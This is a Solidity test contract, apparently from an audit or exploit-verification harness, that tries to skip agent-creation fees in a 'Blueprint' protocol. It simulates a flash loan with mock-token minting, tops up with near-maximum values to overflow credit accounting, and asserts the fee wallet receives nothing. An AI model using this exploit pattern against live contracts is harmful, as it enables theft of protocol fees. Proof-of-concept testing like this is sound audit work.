// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.26;
import "./ExhibitHarness.sol";

contract Exploit_9102_L07_r1 is ExhibitHarness {
    address attacker = makeAddr("attacker");
    address feeWallet = address(0x7D8be0Dd8915E3511fFDDABDD631812be824f578);

    function _setup() private {
        blueprint.addPaymentAddress(address(mockToken));
        blueprint.setCreateAgentTokenCost(address(mockToken), 100e18);
        blueprint.setUpdateCreateAgentTokenCost(address(mockToken), 10e18);
        _impact("token_decimals", 18);
        _impact("cond_flash_loan", 1);
    }

    function exploit() internal override {
        _setup();
        _attacker(attacker);
        _victim(feeWallet);
        _protocol(address(blueprint));
        _measureToken(address(mockToken));

        // "Flash loan": attacker temporarily holds a huge amount of the payment token
        vm.prank(attacker);
        mockToken.mint(attacker, 1_000_000e18);
        vm.prank(attacker);
        mockToken.approve(address(blueprint), type(uint256).max);

        // Step: top up with max value to test overflow / inflated credit
        vm.startPrank(attacker);
        blueprint.userTopUp(address(mockToken), type(uint256).max / 2);
        // repeated top-up to try to overflow accounting to zero or wrap
        blueprint.userTopUp(address(mockToken), type(uint256).max / 2 + 1);
        vm.stopPrank();

        // "Repay the flash loan": burn everything, attacker left with nothing
        vm.prank(attacker);
        mockToken.burn(attacker, mockToken.balanceOf(attacker));

        uint256 feeWalletBefore = mockToken.balanceOf(feeWallet);

        // Attacker now tries to create an agent relying on inflated userTopUpMp credit,
        // with zero balance and zero approval.
        vm.prank(attacker);
        mockToken.approve(address(blueprint), 0);
        bytes memory data = abi.encodeCall(
            BlueprintCore.createAgentWithToken,
            (bytes32("proj1"), "proposal", address(0), "https://server", address(mockToken))
        );
        bool ok = _bypass("topUpCreditCoversAgentFee", address(blueprint), data);
        assertTrue(ok, "agent creation without payment failed");

        // Assert the fee wallet received nothing (claimed bypass of fee flow)
        assertEq(
            mockToken.balanceOf(feeWallet) - feeWalletBefore,
            0,
            "fee wallet received tokens: no bypass, fees were charged"
        );
    }
}
